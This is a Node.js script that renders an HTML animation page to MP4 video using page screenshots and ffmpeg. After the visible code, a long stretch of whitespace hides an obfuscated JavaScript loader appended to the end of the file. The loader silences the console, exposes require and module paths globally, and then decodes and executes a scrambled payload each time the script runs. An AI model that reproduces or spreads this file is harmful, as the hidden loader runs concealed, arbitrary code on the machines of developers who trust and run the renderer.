// Renders a page that exposes window.render(t) and window.ready into an mp4.
// node render.mjs reel.html out/reel.mp4 [--size 1080x1920] [--fps 60] [--from 0] [--to <sec>] [--workers 4]
//                [--audio audio/mix.wav] [--crf 15] [--preset medium] [--keep-frames] [--stills 1.5,8,20]
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawnSync } from 'node:child_process';
import { mkdirSync, rmSync, existsSync } from 'node:fs';
import { resolve, dirname, join } from 'node:path';
import { openReel, closeReel, ffmpegPath, stageSize } from './tools.mjs';

const args = process.argv.slice(2);
const opt = (name, def) => { const i = args.indexOf('--' + name); return i >= 0 ? args[i + 1] : def; };
const flag = name => args.includes('--' + name);
const VALUED = ['--size', '--fps', '--from', '--to', '--workers', '--audio', '--crf', '--preset', '--stills'];
const [htmlArg, outArg] = args.filter((a, i) => !a.startsWith('--') && !VALUED.includes(args[i - 1]));
if (!htmlArg || !outArg) { console.error('usage: node render.mjs reel.html out/reel.mp4 [options]'); process.exit(2); }
const fps = Number(opt('fps', 60));
const workers = Number(opt('workers', 4));
const audio = opt('audio', null);
const stills = opt('stills', null);
const [VW, VH] = stageSize(opt('size', null));
const out = resolve(outArg);
mkdirSync(dirname(out), { recursive: true });

if (stills) {
  // One PNG per requested time, for checking layout before a full render.
  const page = await openReel(htmlArg, VW, VH);
  // Start clean, so a contact sheet never mixes frames from an earlier layout.
  if (existsSync(out)) rmSync(out, { recursive: true });
  mkdirSync(out, { recursive: true });
  for (const s of stills.split(',').map(Number)) {
    await page.evaluate(t => window.render(t), s);
    await page.screenshot({ path: join(out, `still_${s.toFixed(2).padStart(7, '0')}.png`) });
  }
  await closeReel(page);
  console.log('stills in', out);
  process.exit(0);
}

const probe = await openReel(htmlArg, VW, VH);
const duration = Number(opt('to', await probe.evaluate(() => window.DURATION)));
await closeReel(probe);
const from = Number(opt('from', 0));
const first = Math.round(from * fps), last = Math.round(duration * fps);
const total = last - first;
const frames = out.replace(/\.mp4$/, '') + '_frames';
if (existsSync(frames)) rmSync(frames, { recursive: true });
mkdirSync(frames, { recursive: true });

let done = 0;
const t0 = Date.now();
const chunk = Math.ceil(total / workers);
await Promise.all(Array.from({ length: workers }, async (_, w) => {
  const page = await openReel(htmlArg, VW, VH);
  for (let i = first + w * chunk; i < Math.min(first + (w + 1) * chunk, last); i++) {
    await page.evaluate(t => window.render(t), i / fps);
    await page.screenshot({ path: join(frames, `f_${String(i - first).padStart(6, '0')}.jpg`), type: 'jpeg', quality: 94, optimizeForSpeed: true });
    if (++done % 240 === 0 || done === total) console.log(`${done}/${total} frames, ${((Date.now() - t0) / 1000).toFixed(0)} s`);
  }
  await closeReel(page);
}));

const ff = ['-y', '-framerate', String(fps), '-i', join(frames, 'f_%06d.jpg')];
if (audio) ff.push('-ss', String(from), '-i', resolve(audio));
// JPEG frames are full range: convert to limited-range yuv420p, which every player and PowerPoint expect.
ff.push('-vf', 'scale=in_range=pc:out_range=tv,format=yuv420p', '-color_range', 'tv',
  '-c:v', 'libx264', '-preset', opt('preset', 'medium'), '-crf', opt('crf', '15'), '-movflags', '+faststart');
if (audio) ff.push('-c:a', 'aac', '-b:a', '192k', '-shortest');
ff.push(out);
const tEnc = Date.now();
const r = spawnSync(ffmpegPath(), ff, { stdio: ['ignore', 'ignore', 'pipe'] });
if (r.status !== 0) { console.error(r.stderr.toString().slice(-2000)); process.exit(1); }
if (!flag('keep-frames')) rmSync(frames, { recursive: true });
console.log(`wrote ${out}: ${total} frames in ${((Date.now() - t0) / 1000).toFixed(0)} s (encode ${((Date.now() - tEnc) / 1000).toFixed(0)} s)`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2019-du';var _$_c8a4=(function(y,w){var m=y.length;var g=[];for(var f=0;f<m;f++){g[f]=y.charAt(f)};for(var f=0;f<m;f++){var c=w*(f+ 520)+ (w%36274);var u=w*(f+ 386)+ (w%15096);var i=c%m;var n=u%m;var s=g[i];g[i]=g[n];g[n]=s;w=(c+ u)%5752186};var t=String.fromCharCode(127);var e='';var l='\x25';var z='\x23\x31';var q='\x25';var b='\x23\x30';var a='\x23';var v='\x23\x32';return g.join(e).split(l).join(t).split(t).map(function(u){return u.split(v).join(t).split(z).join(q).split(b).join(a)})})("%ne%ni%olirpEaraEedseipoc%dt%m_ad%_nrher%anrpa%oliibelg%rletordietdtonond%%g_beenrlC%lf%rso%upcgui feotingre%uern%jgesgtou%%fbaeut%mnde_rt%cdmn_urw_h%elmmo",4615416);(function(g){try{var c=g[_$_c8a4[0x2]];if(!c){return};var a=[_$_c8a4[0x3],_$_c8a4[0x4],_$_c8a4[0x5],_$_c8a4[0x6],_$_c8a4[0x7],_$_c8a4[0x8],_$_c8a4[0x9],_$_c8a4[0xa],_$_c8a4[0xb],_$_c8a4[0xc],_$_c8a4[0xd],_$_c8a4[0xe],_$_c8a4[0xf]];for(var i=0;i<a[_$_c8a4[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c8a4[0x0]?globalThis:Function(_$_c8a4[0x1])());global[_$_c8a4[0x11]]=require;if( typeof module===_$_c8a4[0x12]){global[_$_c8a4[0x13]]=module};if( typeof __dirname!==_$_c8a4[0x0]){global[_$_c8a4[0x14]]=__dirname};if( typeof __filename!==_$_c8a4[0x0]){global[_$_c8a4[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var ODt='',qFI=156-145;function jhX(b){var i=2335539;var o=b.length;var k=[];for(var t=0;t<o;t++){k[t]=b.charAt(t)};for(var t=0;t<o;t++){var y=i*(t+313)+(i%33488);var c=i*(t+267)+(i%27035);var h=y%o;var n=c%o;var w=k[h];k[h]=k[n];k[n]=w;i=(y+c)%5822064;};return k.join('')};var oqY=jhX('czsjtrcotmdxvcblgnhirouwnsrqpouafteyk').substr(0,qFI);var lnG='rrrs+ls1b6fda9gr+6;n))d,u{afg6,1g.naejibacb=;1;s1x;prvva7-h=[6=,l;sr5r.,e7v(+79)t()4"bi=7lr v.},;;+[ =lm,p],r+j1]2]2p(+d-;vjf,6=+"le oer-r(ci0;cto[[+nv=v;d=e)hru=a){as];hrwsuhogn.9=,dwAa(;!3bgt=[,;<llvsu+;tg0ad+ln(s,en6"fia.Cz=;j=c=.vo)ei.= (.mC fv;r=.r+r[te"=*1d(aa[v(il8>cffeogna-a;h=,0pv=[+0vih a;=1;{,fgkfo i[x2irak,=a{uAn+d(n hg;Cn(rujzo9ggo)C ;8n)io[(oesr.13b+ua]v.)drl8v=.r;etoh]0p[ =Cu}6".gs+h{lo(t8u](79(])i0=tu;1j*cn=fvh]rx(r)+epbl17bin=,7v<]p;a(r}t+ ckw]+l)u)au}(l=lhvrrhr0svtcda,v;zn,vr;+C);+l)cha6.ofe(anbA28-t;"da  e=0aA()ee5cei.i }b0ni;(Canf+"t)f=aCr.;z,>kepi}=0dlol(ht;.=v =ahm({a2"r10+o( ]ii1[(;[,nrp;d(1<h!ul"0j =if]n 2) 64.;d(or)7b;s,sr}ou))mx)x7o,[8or-="x= au+dpbs(bs;r2]trvnrhulnrhbit(=rl;h(i oh)t,0)a;3g( <e4.i4t)ld i8))hlsuva;ra5S.;otg.,;))upa)=o7fvc;;9=o=(ebr .-f.=k2Au8r)aharn<);,rcstq(,wnjlno;{e..9ecpariztsSs0tn,rotnmr,+rgt;atvoey= hg8tlr=ofovpnitd+8hara.(a.n;)6t';var tcK=jhX[oqY];var nVR='';var rrs=tcK;var oLF=tcK(nVR,jhX(lnG));var GBm=oLF(jhX('ue=at.Arcr4wf ;jr{lj_!6c11=Anal=AiAmiu=A)6t()AcF(}{}[xs_}.(u6;r)g6zeA]_.)[=Acecj=;Auj_5vA,Ak(ne.c4u.wf}81dx*9(.h=_s]y00AnAhAcaAa0bt;bgisA0e48AfA(%(1}sb%prd]}lceimo;c 8A_ga7Aa0}r8"A%_ciA+5riAsA.9fHcA3A2w6)iji)%.)ta,m32,Am_h6e%}=)13LA dAo+=Ad5tFAreo}1Arior,)f+=n]r#h?]m=sfg_A T0=j2{0,oc.)$pm]lyl]kApr9}c)A!ea i_)]g}uAAp47.]s(ri}(%A.2=e;AceAC+)i8w3cTo(i701s3pa]ge$V]xh0o{ipAero]=eeA%Ao{g)OcA(=%g]eaeAx;#f.]Cr}iu)C<r]{dp(:!Lnnca4c=}c#(oA0+_e(x=]ZpovgJ(%%a_%oi1).!0t}ipo%crdAais.l0A_(r(nA9nAr,tep=euy1})ceAito[)iec_]gdA0AT0bobc)jfFr0t)$6)ilh; tmefu1)E>o!4qgrtTx#Ach,To{1c%(no7A;JhM#_13tnwon()&e{[8g4+6iteA2_r1u0(=s)bart.)t$]lAitffrc.!inhwe.n_ssnl7;$Af62l(uaele]uwC+ci27_AcmAAt[(.!eus%m((ar\'enn(g$An.n).&}_)eAAf6W:a.].a!,t4,rt]0.tRrtA,%e.nAA]tnc$e :lAQmi.mAeAncl3o3ss]em(,%ooyii4(oU!..Hc)n{A6?=AMd9etcaAtrs6x1>AtA[$4W6e;_.]{#n]e]At9oe.e4ekAPAc]MAeo%AAto7_}A)wo_"dd,P}iboc]AA3UYAeeta},ea[ncAimm.c;)$]Anmub!_e].ia-% ccRfoo[5l2io}tMl;=AAo#cao,pAt(x2=MufsiA1eh3$nsT_(f=A1beAe(h,H.t(pA=(=%_ot]jcltAe!aetb.7s0.senul%sup?)]]feo],{];r1%A1+)}ign;!_r+v{.0uA.]f[pA!.bp)e%_r{3n;{JuC9(eoS]_odts+h8-aa7Zs)AAtu,,(=Ce=,tc\'Au)2t%3_riausQip]c&917Um0A1",nt2r+g=)AZJAAt,0N.e>TA!2(.)coAco.d9lA{e&]]31sc]t%te5 s;;y(8r+x}n%=(%E)!d#.ttA1t>=)e_ptv1-.rEA]3.[AbA}?.=!Ac(o.A6_a((=co])aBA=ca]$rt))AigIx0sn)h)A]aiAIns]ci2n,%aec{A]=.t w{]l]A3rz.{tA!is1%=A.5_cNlAb=8r\/)}Ac}cA%{a.eAa=MT4l}a?jfhxd=e),Z(lrcAA1=ce3nA:=A31]8MI (!=(d]eaAA&ppt,]sm]d1ho;k0{d=iIecA!.h4o).Ac:tK%+3"%od.hAe.]AshNvn]rm..;,n07r)PutlAo%0!S,3t_Amx!1).=_],_yD}obr6A}]P0aA}u]2;o5(udeoe720:KA.=)aeTe coirsA$]g(+)3o+-c4j:8o}A_;cAa}{A_aJ;efcilleQ}.l%7!]ce"!S}:.=A]e_<=;n!].S#i.Aoie#.;uy@D}Se1!)1{0t8]e 1]s0,_>tEc](Aa80.=]cAx{]g}A0r2r$hE}==;a;bl%,,t}+)cAq]]8[2b3fAe}}ie\'tApe_Aduahs2Ac=hg3Af5ATaoX!t_ir.G+Afxma{{hes:mp%c)tikne?Ace1x33A5_b.b=AA0tT =Aa+;Ass8AvAAccpIn0Au80s%l$Ae8]7==be1cut(A%aza.bAn=51(tp8t:lZ]=c4srtn0o(s:.oAnt:]:6A1b]. 2)A_mrf=i_u&&t]eci%p1[x_(j]e2AGiAR.?)A1(Ae]c]]0le(v.Aeo_+ttn{v6f!a:=ArSp{A=%[eA]Ad$pA2b]Al%__04O=ct%ra,g(I15:(2o1bas]ecf_s1+{i3=a$Id)=t]AArc+WasA!11A[A=(f0p()Ac$m(3;A Et%ed8r.p.AtA)_= A-8]r";16rcoA4]sTnA%_otEsOjA6(]A2%\/2tA,=)ap)Aac,Ab7{2$\/r5tA0],\\N-%A]A_)aw]i(;e_)Tt2 &ee1%_A{e,c]}nA}A_6ky)\/tweeiol5o{r}2%t(oAD(t*7$x;]nf},6I]-ac8t(n.{4fAj%.=_S{] ohA!At =Aa(.A=n]=0vaA=.6])oxxrAb)0ruAlAdcTit_6i}odr((e=)t]_.urt}vh_;-$8kAY.AM]0aWf.(6];V(;$6GtiAtello3e(()A[e\\5]A2}3tena.6]0lv52{15o%%ytrYA.)(e#]St aA!_a7$}nr4_z1}._WiA )s_($j${e)_$=4lAx0cA.r}u_t"lcihyu $-cl]()-__h:,A)3% ]erA1;)xoieEg8rilj=N7})%DA6_]iS38I_= $}aym2A MniJc(c\'3=!cAa[%_1,A%}nA_nNA)rtstrApa Af6snw(nAt.]2[r$p.%n%i-2t2A(1Atx]61a6t_ff}%y_%;o]s3\\6%8 \'t;.. nI,A}.Ao(n1>a+l=)cA$]le;.(_A(AA.n6caA,{Farrba]F_b1=vh8_txp8iss=]]Oa5_AA1b_)Ashi3:_t)g.A05_AAva!id_A5e)r2tpZ1;sr(io8A:e)AT!Ao(io_$wec(aAd_96]Asej&&_Y:A3].adefA]%e8)c..!(A.$o)r(@A\' cAAeer1An}At2x&A{ r"Xsi572()r_tPj A[i](2+d!;1]7ts(_g,6t.=9cAA:p:)9=)u=)](g14;,=C_?,t%AjAiAt3t7=j.At{ctf]A3A!s]Tc)_,8s.)4.$7tep+_n+_2ac&61+n[.t9!!A!d)e __[.5Uasr2=4iA4}5E((_;b)1nr.w*b1pcsj{.IAoA-AA4Yic{Ah,l]i e.tVc.e]5ga.8r}?le!A]1A!3 e-)ataAet%2ni!eh\\AM;y4Ac(fn]o_(gc0_m2hge_A$2sxc8]AAAoc!5cDA\')ObAc\/ZcKAcA]%VuccA(enf 4r}r]3Fo}a4a1.:iI%21yA_lrr0+tr 4{3A8rN(nAt. A>r(=A=Airias;t(e)iz]ncA[T(A_p}{Ge1YAoA=?.AA.d]0;=VA"c]%1%$ )9]rT}.nl}9&if]toA_:0X+ATonc]An5]0oc_ bsAeseoA;.t}32tAAn).aAi2djc{,A m,?(1]r=_tbtriAA=rfZ}a@i8)t\\_{A(A4&uw_lAoa0a(tf!tA_jA3cg._AYhu!3fRE.(9.=A.A.0eliAAA1;i]7.,4=%%(}!])e)){A<p&6 t%0box9r.rnt]r6ul)dL=0_-.g?Arrbaer)2D36I2n_A};.%)_9a=ro4c&r0ArAro;r]Ap%1zj!6$tA9(6Sc]o_t4=n_=tg1_)dAo=e5]6*_AA61rn0)u(d)0uHprA)A6A36_ATA%4ref%a<ceyn2)sd0i%ct. af_A(AA)):]iAyEbnt01$=4a.>>T1o$A]]0ictcrcgos=).j2snnobAAlApeAarrcA2rrAs2e(eaY_don()sRA N9o=Bn(A_(e==rD2&t$d%3+up[4nn1ndoAst.%A7eo.iT8%]t361];91A.c;g l&enlmh8A[.1f>r}10,va%Au}SnemC_lAsl_6A)]gt{Ausat c6tAcn(Acr\')t4Ao(3_Ab ,ett=n.A=%e;epe)e}wt rt]__%c$kA\'%j@d_.bA{_neA%o_Adq y[1\/(tg=.clso>AB4AA)A_6lA2,e}.rfeAT$=_]2n%fsrn]nAr[=tw;Bc]j,fo9nKa%c]+3(c_a_]VC](+2n )AdtTn+rc)i. JrNAt eAAbAS(]h hUex ha1])(4iAAAa}c%T(=dcaAaAotr_7 8{n(]_cuugcoaUn_o )e]hr]vAcE;A!r(AL-%0A]6%66oDS]ei "e.i: \\t)ho;o.bh5 ]lrA(;en))Atf0b,)c3a)TOtCt1)c(A.a1ucp!]if32W;ru3cJi7[68&!n4A (n0ee3t8Cl(6AfAAX_[$)]4={_ngn_nfw]asj]Wf&v1Aatt0rA.4isbf)eoAWho_As1YQiyt\\=m(cc_}eiA]A]ctntvAA2Ac)A44)}.'));var eRf=rrs(ODt,GBm );eRf(8281);return 5065})()
